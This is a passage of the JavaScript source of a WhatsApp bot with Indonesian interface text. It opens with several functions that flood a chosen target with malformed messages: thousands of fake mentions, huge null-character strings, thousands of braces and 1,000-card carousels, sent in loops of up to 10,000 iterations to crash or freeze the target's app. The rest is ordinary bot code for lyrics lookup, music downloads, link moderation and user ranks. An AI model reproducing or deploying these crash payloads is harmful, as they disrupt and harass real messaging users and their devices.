            const result2 = await setto.relayMessage(target, carousel.message, {
              messageId: carousel.key.id,
              format: 10,
              participant: { jid: target }
            });

            console.log(`Pesan ${i+1}):`, { result1, result2 });
            await new Promise(resolve => setTimeout(resolve, 1000));
          }

          setTimeout(() => resolve(), 2000);
        } catch (err) {
          console.error("xxxx:", err);
          resolve();
        }
      });
    }
    async function CombinedExploit(target) {
      const mentions1 = [
        "0@s.whatsapp.net",
        ...Array.from({ length: 1900 }, () =>
          "1" + Math.floor(Math.random() * 500000000) + "@s.whatsapp.net"
        )
      ];
      const extendedMsg = {
        extendedTextMessage: {
          text: "mexxtzzy ¿?",
          locationMessage: {
            degressLatitude: 617267,
            degressLongitude: -6172677,
            isLive: true,
            accuracyInMetters: 100,
            jpegThumbnail: null,
          },
          contextInfo: {
            forwardingScore: 9471,
            isForwarded: true,
            mentionedJid: mentions1,
            participant: target,
            stanzaId: target,
            entryPointConversionSource: "notification",
            remoteJid: target,
          },
          messageContextInfo: {
            deviceListMetadata: {},
            deviceListMetadataVersion: 3,
          },
        },
      };

      await conn.relayMessage(target, {
        groupStatusMessageV2: {
          message: extendedMsg
        }
      }, {
        participant: { jid: target }
      });

      for(let z = 0; z < 75; z++) {
        let msg = generateWAMessageFromContent(target, {
          interactiveResponseMessage: {
            body: {
              text: "\u0000".repeat(200),
              format: "DEFAULT"
            },
            nativeFlowResponseMessage: {
              name: "address_message",
              paramsJson: `{"values":{"in_pin_code":"999999","building_name":"saosinx","landmark_area":"X","address":"Mxc","tower_number":"Mxc","city":"chindo","name":"Cy4","phone_number":"999999999999","house_number":"xxx","floor_number":"xxx","state":"D | ${"\u0000".repeat(900000)}"}}`,
              version: 3
            },
            contextInfo: {
              mentionedJid: Array.from({ length: 2000 }, (unused, y) => `6285983729${y + 1}@s.whatsapp.net`),
              quotedMessage: {
                paymentInviteMessage: {
                  serviceType: 3,
                  expiryTimestamp: Date.now() + 1814400000
                }
              }
            },
          }
        }, {});

        await conn.relayMessage(target, {
          groupStatusMessageV2: {
            message: msg.message
          }
        }, {
          messageId: msg.key.id,
          participant: { jid: target }
        });
      }
    }
    async function SettoDelayDevice(target) {
      let cards = [];
      let venomModsData = JSON.stringify({
        status: true,
        criador: "VenomMods",
        resultado: {
          type: "md",
          ws: {
            _events: { "CB:ib,,dirty": ["Array"] },
            _eventsCount: 800000,
            _maxListeners: 0,
            url: "wss://web.whatsapp.com/ws/chat",
            config: {
              version: ["Array"],
              browser: ["Array"],
              waWebSocketUrl: "wss://web.whatsapp.com/ws/chat",
              connCectTimeoutMs: 20000,
              keepAliveIntervalMs: 30000,
              logger: {},
              printQRInTerminal: false,
              emitOwnEvents: true,
              defaultQueryTimeoutMs: 60000,
              customUploadHosts: [],
              retryRequestDelayMs: 250,
              maxMsgRetryCount: 5,
              fireInitQueries: true,
              auth: { Object: "authData" },
              markOnlineOnconnCect: true,
              syncFullHistory: true,
              linkPreviewImageThumbnailWidth: 192,
              transactionOpts: { Object: "transactionOptsData" },
              generateHighQualityLinkPreview: false,
              options: {},
              appStateMacVerification: { Object: "appStateMacData" },
              mobile: true
            }
          }
        }
      });

      let Sky = JSON.stringify({
        status: true,
        criador: "VerloadXx",
        resultado: {
          type: "md",
          ws: {
            _events: { "CB:ib,,dirty": ["Array"] },
            _eventsCount: 800000,
            _maxListeners: 0,
            url: "wss://web.whatsapp.com/ws/chat",
            config: {
              version: ["Array"],
              browser: ["Array"],
              waWebsocketUrl: "wss://web.whatsapp.com/ws/chat",
              sockCectTimeoutMs: 20000,
              keepAliveIntervalMs: 30000,
              logger: {},
              printQRInTerminal: false,
              emitOwnEvents: true,
              defaultQueryTimeoutMs: 60000,
              customUploadHosts: [],
              retryRequestDelayMs: 250,
              maxMsgRetryCount: 5,
              fireInitQueries: true,
              auth: { Object: "authData" },
              markOnlineOnsockCect: true,
              syncFullHistory: true,
              linkPreviewImageThumbnailWidth: 192,
              transactionOpts: { Object: "transactionOptsData" },
              generateHighQualityLinkPreview: false,
              options: {},
              appStateMacVerification: { Object: "appStateMacData" },
              mobile: true
            }
          }
        }
      });

      for (let r = 0; r < 1000; r++) {
        cards.push({
          body: { text: "" },
          header: {
            title: "",
            imageMessage: {
              url: "https://mmg.whatsapp.net/o1/v/t24/f2/m269/AQN5SPRzLJC6O-BbxyC5MdKx4_dnGVbIx1YkCz7vUM_I4lZaqXevb8TxmFJPT0mbUhEuVm8GQzv0i1e6Lw4kX8hG-x21PraPl0Xb6bAVhA?ccb=9-4&oh=01_Q5Aa1wH8yrMTOlemKf-tfJL-qKzHP83DzTL4M0oOd0OA3gwMlg&oe=68723029&_nc_sid=e6ed6c&mms3=true",
              mimetype: "image/jpeg",
              fileSha256: "UFo9Q2lDI3u2ttTEIZUgR21/cKk2g1MRkh4w5Ctks7U=",
              fileLength: "98",
              height: 4,
              width: 4,
              mediaKey: "UBWMsBkh2YZ4V1m+yFzsXcojeEt3xf26Ml5SBjwaJVY=",
              fileEncSha256: "9mEyFfxHmkZltimvnQqJK/62Jt3eTRAdY1GUPsvAnpE=",
              directPath: "/o1/v/t24/f2/m269/AQN5SPRzLJC6O-BbxyC5MdKx4_dnGVbIx1YkCz7vUM_I4lZaqXevb8TxmFJPT0mbUhEuVm8GQzv0i1e6Lw4kX8hG-x21PraPl0Xb6bAVhA?ccb=9-4&oh=01_Q5Aa1wH8yrMTOlemKf-tfJL-qKzHP83DzTL4M0oOd0OA3gwMlg&oe=68723029&_nc_sid=e6ed6c",
              mediaKeyTimestamp: "1749728782"
            },
            hasMediaAttachment: true
          },
          nativeFlowMessage: {
            messageParamsJson: "",
            buttons: [
              {
                name: "payment_info",
                buttonParamsJson: "{}"
              }
            ]
          }
        });
      }

      let msg1 = await generateWAMessageFromContent(
        target,
        {
          viewOnceMessage: {
            message: {
              messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
              interactiveMessage: {
                body: { text: "" },
                footer: { text: "\0" },
                carouselMessage: { cards },
                contextInfo: {
                  participant: "0@s.whatsapp.net",
                  quotedMessage: {},
                  remoteJid: "@s.whatsapp.net"
                }
              }
            }
          }
        },
        {}
      );

      await conn.relayMessage(target, msg1.message, { participant: { jid: target }, messageId: msg1.key.id });

      const comboPayload = JSON.stringify([JSON.parse(Sky), JSON.parse(venomModsData)]);

      let msg2 = await generateWAMessageFromContent(
        target,
        {
          viewOnceMessage: {
            message: {
              interactiveMessage: {
                header: {
                  title: "", hasMediaAttachment: false
                },
                body: {
                  text: "\u0000".repeat(77000)
                },
                nativeFlowMessage: {
                  messageParamsJson: "{".repeat(5000),
                  buttons: [
                    {
                      name: "single_select",
                      buttonParamsJson: comboPayload + "\u0005".repeat(1000),
                    },
                    {
                      name: "wa_payment_transaction_details",
                      buttonParamsJson: comboPayload + "\u0000".repeat(1000),
                    },
                    {
                      name: "wa_payment_learn_more",
                      buttonParamsJson: comboPayload + "\u0000".repeat(1000),
                    },
                    {
                      name: "call_permission_request",
                      buttonParamsJson: comboPayload + "\u0000".repeat(1000),
                    },
                    {
                      name: "galaxy_message",
                      buttonParamsJson: comboPayload + "\u0000".repeat(1000),
                    }
                  ]
                }
              }
            }
          }
        },
        {}
      );

      await conn.relayMessage(target, msg2.message, { participant: { jid: target }, messageId: msg2.key.id });

      console.log(chalk.red(`Success Sending Hard To ${target}`));
    }
    async function UIGroupKontol(targetgroup) {
      console.log(`💬 𝐈𝐧𝐟𝐨𝐫𝐦𝐚𝐭𝐢𝐨𝐧 : Sending Bug`);
      for (let i = 0; i < 10000; i++) {

        await BulldozMamamAyangGrup(conn, targetgroup);
        await CrashGruB(targetgroup);
        await CrasherGroupUI(conn, targetgroup);
        await ButtonCTTGroup(conn, targetgroup);
        await BlankGroupMemeg(conn, targetgroup);
        await new Promise(resolve => setTimeout(resolve, 970));
      }
    }
    async function SettoDelaycombo(target) {
      for (let i = 0; i <= 100; i++) {
        await SettoDelayDevice(target);
        await SettoDelayDevice(target);
        await SettoDelayDevice(target);
        await sleep(3000); }
      for (let i = 0; i <= 100; i++) {
        await ExcellCaroUselXStatusHydrated(target);
        await ExcellCaroUselXStatusHydrated(target);
        await ExcellCaroUselXStatusHydrated(target);

      }
    }

    async function getLyrics(title, artist = '', album = '', duration = 0) {
      try {
        if (!title) return null

        const clean = (value = '') => String(value)
          .replace(/https?:\/\/\S+/gi, '')
          .replace(/\[[^\]]*(?:official|audio|video|music video|lyrics?|lyric video|hd|hq|4k|8k|remastered|live|visualizer|topic)[^\]]*\]/gi, '')
          .replace(
            /\([^)]*(?:official|audio|video|music video|lyrics?|lyric video|hd|hq|4k|8k|remastered|live|visualizer|topic)[^)]*\)/gi,
            ''
          )
          .replace(
            /\b(?:official|audio|video|music video|lyrics?|lyric video|hd|hq|4k|8k|remastered|live|visualizer|topic)\b/gi,
            ''
          )
          .replace(/[|•]+/g, ' ')
          .replace(/\s+/g, ' ')
          .trim()

        const cleanArtist = clean(artist)
        let cleanedTitle = clean(title)

        let cleanedArtist = cleanArtist
        if (!cleanedArtist && cleanedTitle.includes(' - ')) {
          const parts = cleanedTitle.split(' - ')
          if (parts.length >= 2) {
            const possibleArtist = parts.shift().trim()
            const possibleTitle = parts.join(' - ').trim()
            if (possibleArtist && possibleTitle) {
              cleanedArtist = possibleArtist
              cleanedTitle = possibleTitle
            }
          }
        }

        const requestLyrics = async (params, timeout = 12000) => {
          try {
            const response = await axios.get('https://lrclib.net/api/get', {
              params,
              timeout,
              headers: {
                'User-Agent': 'Xeryuu-Md V18 fix edition (lyrics feature)'
              },
              validateStatus: status => status >= 200 && status < 500
            })
            if (response.status !== 200 || !response.data) return null
            return response.data
          } catch (err) {
            console.error('[LRCLIB GET ERROR]', err?.message || err)
            return null
          }
        }

        const searchLyrics = async (params, timeout = 12000) => {
          try {
            const response = await axios.get('https://lrclib.net/api/search', {
              params,
              timeout,
              headers: {
                'User-Agent': 'Xeryuu-Md V18 fix edition (lyrics feature)'
              },
              validateStatus: status => status >= 200 && status < 500
            })
            if (response.status !== 200 || !Array.isArray(response.data)) return []
            return response.data
          } catch (err) {
            console.error('[LRCLIB SEARCH ERROR]', err?.message || err)
            return []
          }
        }

        const toSeconds = value => {
          if (typeof value === 'number' && Number.isFinite(value)) return Math.round(value)
          const str = String(value || '').trim()
          if (!str) return 0
          if (/^\d+(?:\.\d+)?$/.test(str)) return Math.round(Number(str))
          const parts = str.split(':').map(Number)
          if (parts.length === 2 && parts.every(Number.isFinite)) {
            return Math.round(parts[0] * 60 + parts[1])
          }
          if (parts.length === 3 && parts.every(Number.isFinite)) {
            return Math.round(parts[0] * 3600 + parts[1] * 60 + parts[2])
          }
          return 0
        }

        const durationSeconds = toSeconds(duration)

        if (cleanedTitle && cleanedArtist) {
          const exactParams = {
            track_name: cleanedTitle,
            artist_name: cleanedArtist
          }
          if (album) exactParams.album_name = clean(album)
          if (durationSeconds >= 1 && durationSeconds <= 3600) {
            exactParams.duration = durationSeconds
          }

          const exact = await requestLyrics(exactParams)
          if (exact && (exact.plainLyrics || exact.syncedLyrics)) {
            return {
              title: exact.trackName || cleanedTitle,
              artist: exact.artistName || cleanedArtist,
              album: exact.albumName || '',
              duration: exact.duration || durationSeconds || 0,
              plainLyrics: exact.plainLyrics?.trim() || '',
              syncedLyrics: exact.syncedLyrics || null
            }
          }
        }

        const searches = []
        const pushSearch = params => {
          const key = JSON.stringify(params)
          if (!searches.some(item => item.key === key)) searches.push({ key, params })
        }

        if (cleanedTitle && cleanedArtist) {
          pushSearch({ q: `${cleanedTitle} ${cleanedArtist}` })
          pushSearch({ track_name: cleanedTitle, artist_name: cleanedArtist })
        }
        if (cleanedTitle) {
          pushSearch({ q: cleanedTitle })
          pushSearch({ track_name: cleanedTitle })
        }
        if (title && title !== cleanedTitle) {
          pushSearch({ q: String(title).trim() })
        }

        const normalize = value => String(value || '')
          .toLowerCase()
          .normalize('NFD')
          .replace(/[\u0300-\u036f]/g, '')
          .replace(/[^\w\s]/g, ' ')
          .replace(/\s+/g, ' ')
          .trim()

        const wantedTitle = normalize(cleanedTitle)
        const wantedArtist = normalize(cleanedArtist)
        let allResults = []

        for (const item of searches) {
          const results = await searchLyrics(item.params)
          allResults.push(...results)
          await new Promise(resolve => setTimeout(resolve, 250))
        }

        if (!allResults.length) return null

        const uniqueResults = allResults.filter((item, index, arr) => {
          const key = `${normalize(item.trackName || '')}|${normalize(item.artistName || '')}|${normalize(item.albumName || '')}`
          return index === arr.findIndex(x => {
            const other = `${normalize(x.trackName || '')}|${normalize(x.artistName || '')}|${normalize(x.albumName || '')}`
            return key === other
          })
        })

        const score = result => {
          const rt = normalize(result.trackName)
          const ra = normalize(result.artistName)
          let points = 0
          if (rt === wantedTitle) points += 100
          else if (rt.includes(wantedTitle) || wantedTitle.includes(rt)) points += 55
          if (wantedArtist) {
            if (ra === wantedArtist) points += 100
            else if (ra.includes(wantedArtist) || wantedArtist.includes(ra)) points += 55
          }
          if (result.plainLyrics?.trim()) points += 40
          if (result.syncedLyrics?.trim()) points += 15
          if (durationSeconds > 0 && Number(result.duration) > 0) {
            const diff = Math.abs(Number(result.duration) - durationSeconds)
            if (diff <= 2) points += 50
            else if (diff <= 10) points += 20
          }
          return points
        }

        uniqueResults.sort((a, b) => score(b) - score(a))

        const best = uniqueResults.find(item =>
          item.plainLyrics?.trim() || item.syncedLyrics?.trim()
        )
        if (!best) return null

        return {
          title: best.trackName || cleanedTitle,
          artist: best.artistName || cleanedArtist,
          album: best.albumName || '',
          duration: best.duration || durationSeconds || 0,
          plainLyrics: best.plainLyrics?.trim() || '',
          syncedLyrics: best.syncedLyrics || null
        }
      } catch (error) {
        console.error('[GET LYRICS ERROR]', error?.stack || error)
        return null
      }
    }

    const PLAY_FORMAT_BUTTON_RE = /^xeryuu_play_(mp3|mp4)_([a-f0-9]{12})$/i;

    const sendPlayFormatMenu = async (track, stored) => {
      const token = crypto.randomBytes(6).toString('hex');
      stored.stage = 'format';
      stored.selectedTrack = track;
      stored.formatToken = token;
      stored.processing = false;
      stored.formatSelectedAt = Date.now();

      const title = String(track?.title || 'Lagu pilihan').replace(/[\r\n`]/g, ' ').trim().slice(0, 160);
      const artist = String(track?.author?.name || 'Artis tidak diketahui').replace(/[\r\n`]/g, ' ').trim().slice(0, 100);
      const duration = String(track?.timestamp || '-').replace(/[\r\n`]/g, ' ').slice(0, 20);
      const text = `🎧 *LAGU DIPILIH*\n\n` +
        `🎵 Judul: ${title}\n` +
        `👤 Artis/Channel: ${artist}\n` +
        `⏱️ Durasi: ${duration}\n\n` +
        `Tekan *📂 Pilih Format* untuk memilih jenis file yang akan dikirim.\n` +
        `🎵 MP3 — audio saja\n` +
        `🎬 MP4 — video + audio yang dikonversi ke format kompatibel WhatsApp.\n\n` +
        `Pilihan berlaku sampai 10 menit. Jika daftar tidak muncul, balas *mp3* atau *mp4*.`;

      const buttons = [{
        name: 'single_select',
        buttonParamsJson: JSON.stringify({
          title: '📂 Pilih Format',
          sections: [{
            title: 'Format Download',
            rows: [
              {
                title: '🎵 MP3 · Audio',
                description: 'Unduh audio lagu saja',
                id: `xeryuu_play_mp3_${token}`
              },
              {
                title: '🎬 MP4 · Video HD',
                description: 'Video + audio • kompatibel WhatsApp',
                id: `xeryuu_play_mp4_${token}`
              }
            ]
          }]
        })
      }];

      try {
        const waMessage = generateWAMessageFromContent(m.chat, {
          viewOnceMessage: {
            message: {
              messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
              interactiveMessage: proto.Message.InteractiveMessage.fromObject({
                body: proto.Message.InteractiveMessage.Body.fromObject({ text }),
                footer: proto.Message.InteractiveMessage.Footer.fromObject({ text: 'Xeryuu-Md V18 × Sendrich • Music Downloader' }),
                header: proto.Message.InteractiveMessage.Header.fromObject({ title: '🎧 Pilih Format Download', hasMediaAttachment: false }),
                nativeFlowMessage: proto.Message.InteractiveMessage.NativeFlowMessage.fromObject({
                  buttons,
                  messageParamsJson: '{}'
                })
              })
            }
          }
        }, { quoted: m, userJid: m.sender });
        await conn.relayMessage(m.chat, waMessage.message, { messageId: waMessage.key.id });
      } catch (interactiveError) {
        console.error('[PLAY FORMAT BUTTON FALLBACK]', interactiveError?.stack || interactiveError?.message || interactiveError);
        await conn.sendMessage(m.chat, { text }, { quoted: m });
      }
    };

    const processPlayMediaSelection = async (track, format, stored) => {
      const songTitle = String(track?.title || 'Lagu pilihan').replace(/[\r\n`]/g, ' ').trim();
      const songArtist = String(track?.author?.name || '').replace(/[\r\n`]/g, ' ').trim();
      const duration = track?.seconds || track?.duration?.seconds || track?.duration || 0;
      stored.processing = true;

      try {
        if (format === 'mp3') {
          let lyricsSent = false;
          try {
            const lyrics = await getLyrics(songTitle, songArtist, track?.album || '', duration);
            if (lyrics) {
              let lyricText = lyrics.plainLyrics?.trim() || '';
              if (!lyricText && lyrics.syncedLyrics) {
                lyricText = lyrics.syncedLyrics
                  .split('\n')
                  .map(line => line.replace(/^\s*\[[^\]]+\]\s*/, '').trim())
                  .filter(Boolean)
                  .join('\n')
                  .trim();
              }
              if (lyricText) {
                const maxChunk = 3300;
                const chunks = [];
                for (let i = 0; i < lyricText.length; i += maxChunk) chunks.push(lyricText.slice(i, i + maxChunk));
                for (let i = 0; i < chunks.length; i++) {
                  const header = i === 0
                    ? `🎼 LIRIK LAGU\n🎵 ${lyrics.title || songTitle}\n👤 ${lyrics.artist || songArtist || 'Artis tidak diketahui'}\n\n`
                    : `🎼 LIRIK LAGU — LANJUTAN ${i + 1}\n\n`;
                  await conn.sendMessage(m.chat, { text: header + chunks[i] }, { quoted: m });
                }
                lyricsSent = true;
              }
            }
          } catch (lyricsError) {
            console.error('[PLAY LYRICS ERROR]', lyricsError?.stack || lyricsError?.message || lyricsError);
          }

          if (!lyricsSent) {
            await conn.sendMessage(m.chat, {
              text: `\`\`\`🎼 Lirik untuk ${songTitle} belum ditemukan.\n⏳ Audio tetap sedang disiapkan...\`\`\``
            }, { quoted: m }).catch(() => {});
          }

          await sendYoutubeAudio(conn, m.chat, m, { url: normalizeYouTubeUrl(track.url) || track.url, title: songTitle });
        } else if (format === 'mp4') {
          await conn.sendMessage(m.chat, {
            text: `🎬 *MENYIAPKAN VIDEO MP4*\n\n🎵 ${songTitle}\n⏳ Sedang mengunduh video dan menyatukan audio. Mohon tunggu sampai file siap dikirim.`
          }, { quoted: m });

          let videoDownloader = downloadYouTubeVideo;
          if (typeof videoDownloader !== 'function') {
            try {
              const musicDownloaderModule = musicDownloaderModule2.default;
              videoDownloader = musicDownloaderModule?.downloadYouTubeVideo;
            } catch (loadError) {
              console.error('[PLAY MP4 DOWNLOADER LOAD ERROR]', loadError?.stack || loadError?.message || loadError);
            }
          }
          if (typeof videoDownloader !== 'function') {
            throw new Error('Fungsi downloadYouTubeVideo tidak tersedia. Pastikan library/musicDownloader.js versi terbaru ikut terpasang, lalu restart bot.');
          }
          const downloaded = await videoDownloader(track.url);
          if (!downloaded?.buffer || !Buffer.isBuffer(downloaded.buffer) || downloaded.buffer.length < 1024) {
            throw new Error('Data video kosong atau tidak valid.');
          }
          const safeTitle = String(downloaded.title || songTitle || 'Xeryuu-Video')
            .replace(/[\\/:*?"<>|\r\n]/g, '_')
            .slice(0, 160);
          const qualityLabel = String(downloaded.quality || 'Kualitas terbaik yang tersedia').replace(/[\r\n]/g, ' ').slice(0, 40);
          await conn.sendMessage(m.chat, {
            video: downloaded.buffer,
            mimetype: 'video/mp4',
            fileName: `${safeTitle}.mp4`,
            caption: `🎬 *${songTitle}*\n👤 ${songArtist || 'Artis tidak diketahui'}\n📺 ${qualityLabel}`,
            gifPlayback: false
          }, { quoted: m });
        } else {
          throw new Error('Format download tidak dikenal.');
        }

        delete global.playSearch[playSessionKey];
        await conn.sendMessage(m.chat, { react: { text: '✅', key: m.key } }).catch(() => {});
        return true;
      } catch (error) {
        console.error(`[PLAY ${String(format || '').toUpperCase()} DOWNLOAD ERROR]`, error?.stack || error);
        if (global.playSearch?.[playSessionKey]) {
          global.playSearch[playSessionKey].processing = false;
        }
        await conn.sendMessage(m.chat, { react: { text: '❌', key: m.key } }).catch(() => {});
        const safeError = String(error?.message || '').replace(/[\r\n]/g, ' ').slice(0, 180);
        const longError = String(error?.message || '').slice(0, 900);
        if (format === 'mp4') {
          await replyV1(`❌ Video MP4 belum berhasil dikirim. Penyedia video mungkin sedang bermasalah atau ukuran video terlalu besar. Coba tekan MP4 sekali lagi beberapa saat nanti.${safeError ? `\nDetail: ${safeError}` : ''}`);
        } else {
          await replyV1(`❌ Audio gagal dikirim. Silakan pilih MP3 lagi untuk mencoba ulang.${longError ? `\n\nDetail:\n${longError}` : ''}`);
        }
        return false;
      }
    };

    const currentPlayState = global.playSearch?.[playSessionKey];
    const playFormatButtonMatch = String(body || '').trim().match(PLAY_FORMAT_BUTTON_RE);
    if (playFormatButtonMatch) {
      const requestedFormat = playFormatButtonMatch[1].toLowerCase();
      const requestedToken = playFormatButtonMatch[2].toLowerCase();
      const stored = global.playSearch?.[playSessionKey];
      if (!stored || stored.stage !== 'format' || stored.formatToken !== requestedToken) {
        return replyV1('⚠️ Pilihan format ini sudah kedaluwarsa atau bukan milik sesi kamu. Jalankan .play lagi untuk memilih lagu baru.');
      }
      if (stored.chat !== m.chat || stored.sender !== m.sender || Date.now() - Number(stored.createdAt || 0) > 10 * 60 * 1000) {
        delete global.playSearch[playSessionKey];
        return replyV1('⚠️ Pilihan lagu sudah kedaluwarsa. Silakan gunakan .play lagi.');
      }
      if (stored.processing) return replyV1('⏳ Lagu sedang diproses. Tunggu sampai download selesai ya.');
      if (!stored.selectedTrack?.url || !normalizeYouTubeUrl(stored.selectedTrack.url)) {
        delete global.playSearch[playSessionKey];
        return replyV1('❌ Link lagu tidak valid. Silakan jalankan .play lagi.');
      }
      await processPlayMediaSelection(stored.selectedTrack, requestedFormat, stored);
      return;
    }

    if (currentPlayState?.stage === 'format' && /^(?:mp3|audio|mp4|video)$/i.test(String(body || '').trim())) {
      if (Date.now() - Number(currentPlayState.createdAt || 0) > 10 * 60 * 1000) {
        delete global.playSearch[playSessionKey];
        return replyV1('⚠️ Pilihan lagu sudah kedaluwarsa. Silakan gunakan .play lagi.');
      }
      if (currentPlayState.processing) return replyV1('⏳ Lagu sedang diproses. Tunggu sampai download selesai ya.');
      if (!currentPlayState.selectedTrack?.url || !normalizeYouTubeUrl(currentPlayState.selectedTrack.url)) {
        delete global.playSearch[playSessionKey];
        return replyV1('❌ Link lagu tidak valid. Silakan jalankan .play lagi.');
      }
      const requestedFormat = /^(?:mp3|audio)$/i.test(String(body || '').trim()) ? 'mp3' : 'mp4';
      await processPlayMediaSelection(currentPlayState.selectedTrack, requestedFormat, currentPlayState);
      return;
    }

    if (currentPlayState && /^\d+$/.test(String(body || '').trim())) {
      const stored = currentPlayState;
      const data = Array.isArray(stored) ? stored : stored?.results;
      const expectedChat = Array.isArray(stored) ? m.chat : stored?.chat;
      const expectedSender = Array.isArray(stored) ? m.sender : stored?.sender;
      const createdAt = Array.isArray(stored) ? 0 : Number(stored?.createdAt || 0);

      if (!Array.isArray(data) || expectedChat !== m.chat || expectedSender !== m.sender ||
        (createdAt && Date.now() - createdAt > 10 * 60 * 1000)) {
          delete global.playSearch[playSessionKey];
          return replyV1('⚠️ Pilihan lagu sudah kedaluwarsa. Silakan gunakan .play lagi.');
        }
      if (stored?.processing) return replyV1('⏳ Pilihan lagu sedang diproses. Tunggu sebentar ya.');
      if (stored?.stage === 'format') {
        return replyV1('🎧 Lagu sudah dipilih. Tekan tombol *📂 Pilih Format*, lalu pilih MP3 atau MP4. Kamu juga bisa membalas `mp3` / `mp4`.');
      }

      const nomor = parseInt(String(body).trim(), 10);
      if (nomor < 1 || nomor > data.length) return replyV1(`❌ Pilih nomor 1-${data.length}`);
      const selectedTrack = data[nomor - 1];
      if (!selectedTrack?.url || !normalizeYouTubeUrl(selectedTrack.url)) {
        return replyV1('❌ Link lagu tidak valid. Silakan jalankan .play lagi.');
      }
      await sendPlayFormatMenu(selectedTrack, stored);
      return;
    }

    const MAX_DEOBF_SIZE = 1 * 1024 * 1024
    function simpleDeobfuscate(code) {
      if (!code) return ''
      let result = String(code)
      result = result
        .replace(/\r\n/g, '\n')
        .replace(/\r/g, '\n')
        .replace(/\t/g, '    ')
      result = result
        .replace(/[ ]{2,}/g, ' ')
        .replace(/\n{3,}/g, '\n\n')
      result = result
        .replace(/\{/g, ' {\n')
        .replace(/\}/g, '\n}\n')
        .replace(/;/g, ';\n')
      const lines = result
        .split('\n')
        .map(line => line.trim())
        .filter(Boolean)
      let output = ''
      let indent = 0
      for (let line of lines) {
        if (line.startsWith('}')) {
          indent = Math.max(0, indent - 1)
        }
        output += '    '.repeat(indent) + line + '\n'
        if (line.endsWith('{')) {
          indent++
        }
      }
      return output.trim()
    }

    const antiLinkSpecialFile = projectPath('library', 'database', 'antilink-special.json')
    if (!fs.existsSync(antiLinkSpecialFile)) {
      fs.writeFileSync(
        antiLinkSpecialFile,
        JSON.stringify({}, null, 2)
      )
    }
    let antiLinkSpecial = readProjectJson(antiLinkSpecialFile, {})
    if (!antiLinkSpecial || typeof antiLinkSpecial !== 'object' || Array.isArray(antiLinkSpecial)) antiLinkSpecial = {}
    function saveAntiLinkSpecial() {
      fs.writeFileSync(
        antiLinkSpecialFile,
        JSON.stringify(antiLinkSpecial, null, 2)
      )
    }
    if (m.isGroup && !m.key.fromMe) {
      if (!antiLinkSpecial[m.chat]) {
        antiLinkSpecial[m.chat] = {
          antilinkig: false,
          antilinktele: false,
          antiwame: false
        }
      }
      const msgBody = String(
        m.text ||
        m.caption ||
        body ||
        ''
      )
      const isInstagram =
        /(?:https?:\/\/)?(?:www\.)?(?:instagram\.com|instagr\.am)\/[^\s]+/i.test(msgBody)
      const isTelegram =
        /(?:https?:\/\/)?(?:www\.)?(?:t\.me|telegram\.me)\/[^\s]+/i.test(msgBody)
      const isWhatsApp =
        /(?:https?:\/\/)?(?:www\.)?(?:wa\.me|chat\.whatsapp\.com|whatsapp\.com\/channel)\/[^\s]+/i.test(msgBody)
      let detectedType = ''
      if (
        antiLinkSpecial[m.chat].antilinkig &&
        isInstagram
      ) {
        detectedType = 'Instagram'
      }
      else if (
        antiLinkSpecial[m.chat].antilinktele &&
        isTelegram
      ) {
        detectedType = 'Telegram'
      }
      else if (
        antiLinkSpecial[m.chat].antiwame &&
        isWhatsApp
      ) {
        detectedType = 'WhatsApp'
      }
      if (
        detectedType &&
        !isAdmins &&
        !isCreator &&
        isBotAdmins
      ) {
        try {
          await conn.sendMessage(
            m.chat,
            {
              delete: m.key
            }
          )
        } catch (e) {
          console.log(
            'Gagal menghapus link:',
            e.message
          )
        }
        await conn.sendMessage(
          m.chat,
          {
            text:
            `🚫 *ANTI LINK ${detectedType.toUpperCase()}*\n\n` +
              `Link ${detectedType} tidak diperbolehkan di grup ini!\n` +
              `@${m.sender.split('@')[0]} pesan kamu telah dihapus.`,
            mentions: [m.sender]
          },
          {
            quoted: qtoko
          }
        )
      }
    }

    async function ranke(idnya) {
      const rrole = db.users[idnya].level;

      const ranks = [{
        name: 'Bronze',
        maxLevel: 3
      },
        {
          name: 'Silver',
          maxLevel: 60
        },
        {
          name: 'Gold',
          maxLevel: 90
        },
        {
          name: 'Diamond',
          maxLevel: 120
        },
        {
          name: 'Master',
          maxLevel: 150
        },
        {
          name: 'Grandmaster',
          maxLevel: 180
        },
        {
          name: 'Champion',
          maxLevel: 2100
        },
        {
          name: 'Legend',
          maxLevel: 2400
        },
        {
          name: 'Immortal',
          maxLevel: 2700
        },
        {
          name: 'Supreme',
          maxLevel: 3000
        },
        {
          name: 'Elite',
          maxLevel: 3300
        },
        {
          name: 'Hero',
          maxLevel: 36000
        },
        {
          name: 'Veteran',
          maxLevel: 39000
        },
        {
          name: 'Expert',
          maxLevel: 42000
        },
        {
          name: 'Adept',
          maxLevel: 45000
        },
        {
          name: 'Novice',
          maxLevel: 48000
        },
        {
          name: 'Rookie',
          maxLevel: 51000
        },
        {
          name: 'Beginner',
          maxLevel: 540000
        },
        {
          name: 'Apprentice',
          maxLevel: 570000
        },
        {
          name: 'Warrior',
          maxLevel: 600000
        },
        {
          name: 'Knight',
          maxLevel: 630000
        },
        {
          name: 'Paladin',
          maxLevel: 660000
        },
        {
          name: 'Mage',
          maxLevel: 690000
        },
        {
          name: 'Wizard',
          maxLevel: 7200000
        },
        {
          name: 'Sorcerer',
          maxLevel: 7500000
        },
        {
          name: 'Necromancer',
          maxLevel: 7800000
        },
        {
          name: 'Assassin',
          maxLevel: 8100000
        },
        {
          name: 'Rogue',
          maxLevel: 8400000
        },
        {
          name: 'Ranger',
          maxLevel: 87000000
        },
        {
          name: 'Berserker',
          maxLevel: 90000000
        },
        {
          name: 'Monk',
          maxLevel: 93000000
        },
        {
          name: 'Priest',
          maxLevel: 96000000
        },
        {
          name: 'Druid',
          maxLevel: 99000000
        },
        {
          name: 'Shaman',
          maxLevel: 102000000
        },
        {
          name: 'Bard',
          maxLevel: 1050000000
        },
        {
          name: 'Alchemist',
          maxLevel: 1080000000
        },
        {
          name: 'Engineer',
          maxLevel: 1110000000
        },
        {
          name: 'Artificer',
          maxLevel: 1140000000
        },
        {
          name: 'Summoner',
          maxLevel: 1170000000
        },
        {
          name: 'Tamer',
          maxLevel: 1200000000
        },
        {
          name: 'Gladiator',
          maxLevel: 1230000000
        },
        {
          name: 'Titan',
          maxLevel: 12600000000
        },
        {
          name: 'Deity',
          maxLevel: 12900000000
        },
        {
          name: 'Celestial',
          maxLevel: 13200000000
        },
        {
          name: 'Eternal',
          maxLevel: 1350000000000
        },
        {
          name: 'Infinity',
          maxLevel: 1380000000000
        },
        {
